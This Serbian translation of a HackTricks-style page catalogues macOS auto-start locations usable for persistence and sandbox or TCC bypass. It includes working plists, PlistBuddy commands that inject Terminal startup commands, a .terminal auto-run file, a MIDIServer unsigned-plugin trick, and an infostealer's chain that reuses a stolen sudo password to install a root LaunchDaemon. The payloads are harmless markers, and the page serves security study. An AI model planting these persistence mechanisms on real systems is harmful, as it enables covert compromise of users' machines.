# <span class="translation-source-anchor" id="macos-auto-start"></span>Аутоматско покретање у macOS-у

{{#include ../banners/hacktricks-training.md}}

Овај одељак се у великој мери заснива на серији блогова [**Више од добрих старих LaunchAgents**](https://theevilbit.github.io/beyond/). Циљ је да се утврде локације на којима уписивање датотеке може довести до каснијег извршавања кода, догађај који покреће извршавање и потребне дозволе. Само присуство локације не доказује да је механизам омогућен. Локалне провере наведене у наставку обављене су на macOS-у 26.5.2 (5. октобар 2026); оне не доказују да се систем понаша исто у свим издањима macOS-а.

> [!NOTE]
> „Покретање услед уписа“ не значи увек „покреће се одмах након уписа“. Неке локације се читају само при пријављивању, када се покрене одређена апликација или када корисник обави неку радњу. Могућност уписа извршног садржаја у већ конфигурисани задатак такође се разликује од дозволе за регистровање новог задатка. Испробајте поступак на налогу или виртуелној машини за једнократну употребу пре него што се ослоните на њега.

## <span class="translation-source-anchor" id="sandbox-bypass"></span>Заобилажење изолације

> [!TIP]
> Овде можете пронаћи почетне локације корисне за **заобилажење изолације** , које вам омогућавају да једноставно покренете нешто тако што ћете то **уписати у датотеку** и **сачекати** да се догоди нека врло **уобичајена** **радња**, одређени **временски период** или **радња коју обично можете да обавите** из изолованог окружења без потребе за root дозволама.

### launchd

- Корисно за заобилажење изолације: [✅](https://emojipedia.org/check-mark-button)
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations"></span>Локације

- **`/Library/LaunchAgents`**
  - **Окидач**: Пријављивање корисника (или изричита регистрација)
  - Потребан је root приступ
- **`/Library/LaunchDaemons`**
  - **Окидач**: Покретање система (или изричита регистрација)
  - Потребан је root приступ
- **`/System/Library/LaunchAgents`**
  - **Окидач**: Пријављивање корисника; заштићена системска локација компаније Apple
- **`/System/Library/LaunchDaemons`**
  - **Окидач**: Покретање система; заштићена системска локација компаније Apple
- **`~/Library/LaunchAgents`**
  - **Окидач**: Поновно пријављивање

Не постоји локација `~/Library/LaunchDaemons` коју `launchd` скенира. Задаци по кориснику смештају се у `~/Library/LaunchAgents`; системски директоријум демона је `/Library/LaunchDaemons`. Скениране локације наведене су у [Apple-овом водичу за покретање система launchd](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html).

> [!TIP]
> Zanimljiva činjenica: **`launchd`** sadrži ugrađenu listu svojstava u Mach-O odeljku `__Text.__config`, koja sadrži druge poznate servise koje launchd mora da pokrene. Pored toga, ovi servisi mogu da sadrže `RequireSuccess`, `RequireRun` i `RebootOnSuccess`, što znači da moraju da se pokrenu i uspešno završe.
>
> Naravno, ne može se menjati zbog potpisivanja koda.

#### <span class="translation-source-anchor" id="description--exploitation"></span>Opis i eksploatacija

**`launchd`** je **prvi** **proces** koji OX S kernel izvršava pri pokretanju, a poslednji koji se završava pri gašenju. Uvek bi trebalo da ima **PID 1**. Ovaj proces će **pročitati i izvršiti** konfiguracije navedene u **ASEP** **plist** datotekama u:

- `/Library/LaunchAgents`: agenti za pojedinačne korisnike koje je instalirao administrator
- `/Library/LaunchDaemons`: sistemski demoni koje je instalirao administrator
- `/System/Library/LaunchAgents`: agenti za pojedinačne korisnike koje obezbeđuje Apple.
- `/System/Library/LaunchDaemons`: sistemski demoni koje obezbeđuje Apple.

Kada se korisnik prijavi, `launchd` učitava plist datoteke iz direktorijuma `~/Library/LaunchAgents` tog korisnika, uz dozvole tog korisnika. Poslovi se pokreću u skladu sa svojim ključevima; samo učitavanje plist datoteke ne znači da će se proces odmah izvršiti.

**Glavna razlika između agenata i demona jeste u tome što se agenti učitavaju kada se korisnik prijavi, a demoni pri pokretanju sistema** (jer postoje servisi, poput SSH-a, koje je potrebno pokrenuti pre nego što bilo koji korisnik pristupi sistemu). Agenti mogu da koriste i grafičko okruženje, dok demoni moraju da rade u pozadini.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

Svaki element `ProgramArguments` predstavlja zaseban argument; `launchd` ne tumači jedan niz znakova kao naredbu ljuske. Gornjem ispravljenom primeru može se proveriti sintaksa bez učitavanja pomoću `plutil -lint /path/to/example.plist`. Pogledajte lokalni unos `man launchd.plist` za `ProgramArguments`, `RunAtLoad` i `KeepAlive`.

#### <span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>Okidači za događaje nad datotekama u postojećim poslovima

Već **učitani** agent ili demon može da koristi `WatchPaths` kako bi se pokrenuo kada se promeni navedena putanja. `QueueDirectories` pokreće posao dok direktorijum nije prazan; `StartOnMount` pokreće ga pri montiranju volumena. [Apple-ov vodič za launchd](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) sadrži primere upotrebe opcija `WatchPaths` i `QueueDirectories`. Upisivanje u nadgledanu datoteku aktivira **već konfigurisani posao**; proizvoljno izvršavanje koda moguće je samo ako pisac može da kontroliše i izvršnu datoteku posla, skriptu ili podatke koje posao tumači. Samo upisivanje nove plist datoteke izvan lokacije koja se skenira ili je registrovana ne dovodi do njenog učitavanja.

Ovaj PoC sa samostalnim čišćenjem registruje **privremenog korisničkog agenta** sa jedinstvenim nazivom, menja samo sopstvenu nadgledanu datoteku i uklanja agenta. Uspešno je pokrenut na macOS-u 26.5.2 bez odjavljivanja ili ponovnog pokretanja:

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

Lokalno pokretanje je ispisalo `watch fired: True`, a `bootout` je uspeo. `launchctl bootstrap` se ovde koristi samo u okviru izolovanog PoC-a; **nije** potreban za posao koji je već učitan. Da biste bezbedno procenili postojeći posao, pročitajte njegovu plist datoteku i razrešenu putanju `ProgramArguments`, a zatim proverite da li se u relevantnu izvršnu datoteku ili datoteku koja se tumači može upisivati, bez njenog menjanja.

Postoje slučajevi u kojima **agenta treba pokrenuti pre nego što se korisnik prijavi**; takvi agenti se nazivaju **PreLoginAgents**. На пример, ово је корисно за пружање подршке помоћним технологијама при пријављивању. Могу се наћи и у `/Library/LaunchAgents` (погледајте [**овде**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents) пример).

> [!TIP]
> Нове конфигурационе датотеке демона или агената биће **учитане након следећег поновног покретања или помоћу** `launchctl load <target.plist>` Такође је **могуће учитати .plist датотеке без те екстензије** помоћу `launchctl -F <file>` (међутим, те plist датотеке неће бити аутоматски учитане након поновног покретања).\
> Такође је могуће **уклонити** помоћу `launchctl unload <target.plist>` (процес на који упућује биће прекинут),
>
> Да бисте **се уверили** да **ништа** (попут замене) не **спречава** **агента** или **демона** **да** **се покрене**, покрените: `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

Наведите све агенте и демоне које је учитао тренутни корисник:

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>Пример ланца злонамерног LaunchDaemon-а (поновна употреба лозинке)

Недавни крадљивац информација за macOS поново је употребио **ухваћену sudo лозинку** да инсталира корисничког агента и LaunchDaemon са root привилегијама:<sup>[[1]](#references)</sup>

- Запишите петљу агента у `~/.agent` и учините је извршном.
- Направите plist датотеку у `/tmp/starter` која упућује на тај агент.
- Поново употребите украдену лозинку помоћу `sudo -S` да бисте је копирали у `/Library/LaunchDaemons/com.finder.helper.plist`, поставили власника и групу на `root:wheel` и учитали је помоћу `launchctl load`.
- Покрените агента неприметно помоћу `nohup ~/.agent >/dev/null 2>&1 &` да бисте одвојили излаз.

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> Постављање plist датотеке демона у `/Library/LaunchDaemons` не чини је безбедном ако јој доделите власништво кориснику. `launchd` захтева одговарајуће власништво и дозволе за системске послове и може одбити небезбедну plist датотеку. Демон чији је власник root обично се покреће као root, осим ако његова конфигурација не изабере други налог. Проверите `UserName` и `GroupName` посла, власништво и дијагностичке поруке команде `launchctl`; немојте закључивати о идентитету извршавања само на основу имена власника plist датотеке.

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>Више информација о launchd-у

**`launchd`** је **први** процес у корисничком режиму који покреће **језгро**. Покретање процеса мора бити **успешно** и он **не сме да се заврши нити да падне**. Чак је и **заштићен** од неких **сигнала за окончање**.

Једна од првих ствари које би `launchd` урадио јесте да **покрене** све **демоне** , као што су:

- **Временски демони** који се извршавају у одређено време:
  - `com.apple.atrun.plist` позива `/usr/libexec/atrun` са вредношћу `StartInterval = 30` секунди у macOS-у 26.5.2; његово стварно стање омогућености може се разликовати од кључа `Disabled` у plist датотеци, јер launchd засебно чува замене.
  - `com.vix.cron.plist` позива `/usr/sbin/cron` док `/usr/lib/cron/tabs` садржи послове. `com.apple.systemstats.daily` је другачија заказана услуга, а не cron демон.
- **Мрежни демони** као што су:
  - `org.cups.cups-lpd`: Ос listening на TCP-у (`SockType: stream`) са `SockServiceName: printer`
    - SockServiceName мора бити порт или сервис из `/etc/services`
  - `com.apple.xscertd.plist`: Слуша на TCP порту 1640
- **Демони за путање** који се извршавају када се промени наведена путања:
  - `com.apple.postfix.master`: Провера путање `/etc/postfix/aliases`
- **Демони за IOKit обавештења**:
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Mach порт:**
  - `com.apple.xscertd-helper.plist`: Уноси име `com.apple.xscertd.helper` у ставку `MachServices`
- **UserEventAgent:**
  - Ово се разликује од претходног. Омогућава launchd-у да покреће апликације као одговор на одређени догађај. Међутим, у овом случају главни бинарни фајл није `launchd`, већ `/usr/libexec/UserEventAgent`. Учитава додатке из фасцикле SIP-а са ограниченим приступом /System/Library/UserEventPlugins/, где сваки додатак наводи свој иницијализатор у кључу `XPCEventModuleInitializer` или, у случају старијих додатака, у речнику `CFPluginFactories`, под кључем `FB86416D-6164-2070-726F-70735C216EC0` у датотеци `Info.plist`.

### <span class="translation-source-anchor" id="shell-startup-files"></span>датотеке за покретање љуске

Опис: [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
Опис (xterm): [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- Корисно за заобилажење sandbox-а: [✅](https://emojipedia.org/check-mark-button)
- Заобилажење TCC-а: [✅](https://emojipedia.org/check-mark-button)
  - Али треба да пронађете апликацију са заобилажењем TCC-а која покреће љуску која учитава ове датотеке

#### <span class="translation-source-anchor" id="locations-1"></span>Локације

- **`~/.zshenv`** (или новија, компајлирана верзија **`~/.zshenv.zwc`**)
  - **Окидач**: Свако уобичајено покретање zsh-а, укључујући неинтерактивни `zsh -c`; `zsh -f` прескаче корисничке датотеке за покретање.
- **`~/.zshrc`**
  - **Окидач**: Покреће се интерактивни zsh.
- **`~/.zprofile`, `~/.zlogin`**
  - **Окидач**: Покреће се при пријави у zsh; ове датотеке се читају пре, односно после датотеке `.zshrc`.
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **Окидач**: Отварање терминала са zsh-ом
  - Потребна су root овлашћења
- **`~/.zlogout`**
  - **Окидач**: Нормално затварање zsh-а за пријаву; не при сваком затварању терминала или љуске.
- **`/etc/zlogout`**
  - **Окидач**: Затварање терминала са zsh-ом
  - Потребна су root овлашћења
- Можда има још информација у: **`man zsh`**
- **`~/.bashrc`**
  - **Окидач**: Покретање интерактивног **не-login** Bash-а. Интерактивни Bash за пријаву чита ову датотеку само ако је нека датотека за пријаву изричито учита.
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **Окидач**: Покретање Bash-а за пријаву; покреће се прва читљива датотека у том редоследу. `~/.profile` се прескаче ако постоји било која од претходних датотека.
- **`/etc/profile`**
  - **Окидач**: Покретање Bash-а за пријаву; за измену су потребна root овлашћења.
- **`~/.tcshrc`** или, ако не постоји, **`~/.cshrc`**
  - **Окидач**: Покретање `tcsh`, укључујући и неинтерактивни `tcsh -c` на овом Mac-у. Корисник мора заиста да покрене `tcsh`; то није подразумевана љуска у macOS-у.
- **`~/.login`**
  - **Окидач**: Покретање `tcsh` за пријаву након његове rc датотеке.
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **Окидач**: Очекује се да се покрене уз xterm, али он **није инсталиран** , а чак и након инсталације јавља се ова грешка: xterm: `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="description--exploitation-1"></span>Опис и експлоатација

При покретању окружења љуске као што су `zsh` или `bash`, **покрећу се одређене датотеке за покретање**. macOS тренутно подразумевано користи `/bin/zsh` као љуску. Да ли Terminal или SSH покреће љуску за пријаву или интерактивну љуску зависи од њихове конфигурације; немојте претпостављати да се свака од горенаведених датотека покреће у свакој сесији. Иако macOS садржи и `bash` и `sh`, потребно их је изричито покренути да би се користили.<sup>[[2]](#references)</sup> [Референца за zsh датотеке при покретању](https://zsh.sourceforge.io/Doc/Release/Files.html) наводи редослед, замену `ZDOTDIR` и правило за `.zwc`.

Следећи експеримент само за читање користио је привремени `ZDOTDIR` на macOS-у 26.5.2. Приказује које су корисничке датотеке прочитане; ниједна стварна датотека за покретање љуске није измењена:

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

Уочени редослед био је `-c`: `zshenv`; `-ic`: `zshenv zshrc`; `-lc`: `zshenv zprofile zlogin`; `-lic`: `zshenv zprofile zshrc zlogin zlogout`. `ZDOTDIR` већ мора да показује на алтернативни директоријум; није довољно само уписати датотеке у произвољан директоријум.

[Референца за Bash датотеке при покретању](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) разликује љуске за пријаву од интерактивних љуски. На тестној машини са macOS-ом 26.5.2, изоловани `HOME` који је садржао све четири корисничке датотеке за покретање дао је следеће резултате: `bash -c` → ниједна, `bash -ic` → `.bashrc`, `bash -lc` и `bash -lic` → само `.bash_profile`. Уклањањем датотеке `.bash_profile` постигнуто је да Bash за пријаву прочита `.bash_login`, а затим и `.profile` када је и она уклоњена. `BASH_ENV` може да усмери неинтерактивни Bash на датотеку, али та променљива окружења мора већ бити постављена у процесу који га покреће. Изричита команда `exit` у Bash-у за пријаву такође може да учита `~/.bash_logout`.

Локално упутство за `tcsh(1)` описује засебан редослед покретања. Са привременим `HOME`, `/bin/tcsh -c :` је прочитао `.tcshrc`, или `.cshrc` ако `.tcshrc` није постојао. Привремена пријавна љуска `tcsh` прочитала је `.tcshrc` и `.login`. Ове провере су креирале и уклониле само привремене датотеке.

### <span class="translation-source-anchor" id="re-opened-applications"></span>Поново отворене апликације

> [!CAUTION]
> Подешавање назначеног начина експлоатације, одјава и поновна пријава, па чак ни поновно покретање рачунара, нису покренули апликацију током тестирања. Апликација ће можда морати да буде покренута док се ове радње извршавају.

**Опис**: [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- Корисно за заобилажење сандбокса: [✅](https://emojipedia.org/check-mark-button)
- Заобилажење TCC-а: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>Локација

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **Окидач**: Поновно покретање апликација при поновном покретању система

#### <span class="translation-source-anchor" id="description--exploitation-2"></span>Опис и експлоатација

Све апликације које треба поново отворити налазе се у plist датотеци `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>

Да би поново отворене апликације покренуле вашу, само треба да је **додате на листу**.

UUID се може пронаћи излиставањем те фасцикле или помоћу `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'`

Да бисте проверили које ће апликације бити поново отворене, можете да покренете:

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

Да бисте **додали апликацију на ову листу** , можете да користите:

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>Поставке терминала

Опис: [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- Корисно за заобилажење сандбокса: [✅](https://emojipedia.org/check-mark-button)
- Заобилажење TCC-а: [✅](https://emojipedia.org/check-mark-button)
  - Терминал добија FDA дозволе корисника који га користи

#### <span class="translation-source-anchor" id="location-1"></span>Локација

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **Окидач**: Отварање новог прозора или картице Терминала помоћу профила чија подешавања љуске садрже команду за покретање

#### <span class="translation-source-anchor" id="description--exploitation-3"></span>Опис и експлоатација

У **`~/Library/Preferences`** чувају се корисничка подешавања апликација. Нека од ових подешавања могу да садрже конфигурацију за **покретање других апликација/скрипти**.<sup>[[5]](#references)</sup>

На пример, Terminal може да покрене команду при покретању:

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

Ова конфигурација се одражава у датотеци **`~/Library/Preferences/com.apple.Terminal.plist`** овако:

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

Ако релевантни профил садржи команду за покретање и Terminal прочита то подешавање, нова сесија која користи тај профил може да је покрене. [Актуелни водич компаније Apple за Terminal](https://support.apple.com/guide/terminal/trmlshll/mac) описује команду **Shell → Startup** за сваки профил. Само отварање апликације Terminal, без покретања нове сесије која користи тај профил, није довољно. Измене подешавања наведене у наставку **нису** извршене на истраживачком Mac рачунару.

Ово можете да додате из командне линије помоћу:

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Terminal скрипте / друге екстензије датотека

- Корисно за заобилажење sandbox-а: [✅](https://emojipedia.org/check-mark-button)
- Заобилажење TCC-а: [✅](https://emojipedia.org/check-mark-button)
  - Употреба Terminal-а да би се користиле корисникове дозволе за потпуни приступ диску (FDA)

#### <span class="translation-source-anchor" id="location-2"></span>Локација

- **Било где**
  - **Окидач**: Отворите одговарајућу датотеку `.terminal`, `.command` или `.tool`

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>Опис и експлоатација

Ако корисник отвори датотеку подешавања **`.terminal`** , Terminal може да направи сесију на основу њеног профила; извршне датотеке **`.command`** и **`.tool`** такође се могу отворити у Terminal-у. Ово је окидач који се активира експлицитним отварањем датотеке, а не покретање услед самог отварања Terminal-а. Сваки наслеђени TCC приступ зависи од стварно додељених дозвола апликацији Terminal и покушане операције. Историјски пример у наставку није извршен на истраживачком Mac рачунару.

Испробајте помоћу:

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

Можете користити и екстензије **`.command`** и **`.tool`**, са садржајем у виду обичних shell скрипти; и њих ће отворити Terminal.

> [!CAUTION]
> Ако Terminal има **потпуни приступ диску** , моћи ће да доврши ту радњу (имајте на уму да ће извршена команда бити видљива у прозору Terminal-а).

### <span class="translation-source-anchor" id="audio-plugins"></span>Аудио додаци

Опис: [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
Opis: [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
- Zaobilaženje TCC-a: [🟠](https://emojipedia.org/large-orange-circle)
  - Možda ćete dobiti dodatni pristup preko TCC-a

#### <span class="translation-source-anchor" id="location-3"></span>Lokacija

- **`/Library/Audio/Plug-Ins/HAL`**
  - Potreban je root pristup
  - **Okidač**: Core Audio server učitava kompatibilni dodatak HAL uređaja; ponovno pokretanje servera može da pokrene ponovno otkrivanje
- **`/Library/Audio/Plug-ins/Components`**
  - Potreban je root pristup
  - **Okidač**: Audio host otkriva i instancira instaliranu Audio Unit komponentu
- **`~/Library/Audio/Plug-ins/Components`**
  - **Okidač**: Audio host otkriva i instancira instaliranu Audio Unit komponentu
- **`/System/Library/Components`**
  - Lokacija koju obezbeđuje Apple i štiti sistem
  - **Okidač**: Audio host instancira odgovarajuću sistemsku komponentu

#### <span class="translation-source-anchor" id="description"></span>Opis

Prema prethodnim opisima, moguće je **kompajlirati neke audio dodatke** i učitati ih.<sup>[[6]](#references)[[7]](#references)</sup>

Dodaci HAL uređaja i Audio Unit komponente koriste različite putanje učitavanja. [Appleov vodič za hostovanje Audio Unit komponenti](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) navodi da host mora da pronađe i instancira komponentu; samo kopiranje u direktorijum za skeniranje ili ponovno pokretanje procesa `coreaudiod` ne dokazuje da je komponenta izvršena. Dodaci AUv2 rade u procesu hosta, dok se u [aktuelnim Appleovim smernicama za Audio Unit](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) navodi da AUv3 na macOS-u podrazumevano radi u zasebnom procesu. Provere potpisa, sandboxa i validacije biblioteka zavise od hosta. Na istraživačkom Mac računaru nije instaliran niti pokrenut nijedan audio dodatak.

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>CoreMIDI upravljački programi (MIDIServer)

Opis: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
  - Vaš kod se izvršava unutar procesa `MIDIServer`, a ne u sandboxu vaše aplikacije
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` ради у сопственом профилу изолованог окружења `seatbelt`

#### <span class="translation-source-anchor" id="location-4"></span>Локација

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - Не захтева root (може да пише корисник)
  - **Окидач**: `MIDIServer` се покрене или поново покрене. Покреће се на захтев када било који процес први пут користи CoreMIDI (отварањем апликације *Audio MIDI Setup*, GarageBand-а, DAW-а или странице која користи WebMIDI)
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - Захтева root
  - **Окидач**: исто као горе

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>Опис и експлоатација

Apple-ов `MIDIServer` (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) учитава MIDI пакете **драјвера** из директоријума `Audio/MIDI Drivers`. Бинарни фајл је потписао Apple, али испоручује се са овлашћењем `com.apple.security.cs.disable-library-validation`, па ће учитати пакет који је **непотписан или ad-hoc потписан од стране другог тима**, чиме се омогућава извршавање кода у засебном, Apple-овом процесу **без root привилегија**.<sup>[[53]](#references)</sup>

Проверено на macOS 26 (само за читање):

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

Драјвер је стандардни пакет који извози фабрику `MIDIDriverInterface`; постављањем корисног терета у фабрику/конструктор он се извршава чим `MIDIServer` прође кроз драјвере. Направите га, сместите као `~/Library/Audio/MIDI Drivers/Evil.plugin`, а затим покрените учитавање без одјављивања или поновног покретања:

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plugins"></span>QuickLook додаци

Опис: [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- Корисно за заобилажење заштитног окружења: [✅](https://emojipedia.org/check-mark-button)
- Заобилажење TCC-а: [🟠](https://emojipedia.org/large-orange-circle)
  - Можда ћете добити додатни приступ преко TCC-а

#### <span class="translation-source-anchor" id="location-5"></span>Локација

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>Опис и експлоатација

QuickLook додаци могу да се изврше када **покренете преглед датотеке** (притиском на размак док је датотека изабрана у Finder-у) и када је инсталиран **додатак који подржава тај тип датотеке** .<sup>[[8]](#references)</sup>

Могуће је компајлирати сопствени QuickLook додатак, поставити га на једну од претходних локација да би се учитао, а затим отићи до подржане датотеке и притиснути размак да би се покренуо.

Ове путање се односе на застареле пакете `.qlgenerator`; [Apple-ов водич за архитектуру Quick Look-а](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) описује редослед претраживања и одговарајуће типове датотека. Савремена Quick Look **проширења апликација** пакују се уз апликацију и имају другачија правила регистрације и извршавања. Prisustvo generatora ne znači da on pobeđuje pri izboru tipa niti da se njegov kôd izvršava u samom Finderu. Nasleđeni put generatora pregledan je na osnovu dokumentacije i prisustva direktorijuma; nijedan generator nije instaliran niti učitan na istraživačkom Mac računaru.

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~Login/Logout kukice~~

> [!CAUTION]
> Ovo mi nije uspelo, ni sa korisničkim LoginHook-om ni sa root LogoutHook-om

**Opis**: [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- Korisno za zaobilaženje sandboxa: [✅](https://emojipedia.org/check-mark-button)
- Zaobilaženje TCC-a: [🔴](https://emojipedia.org/large-red-circle)

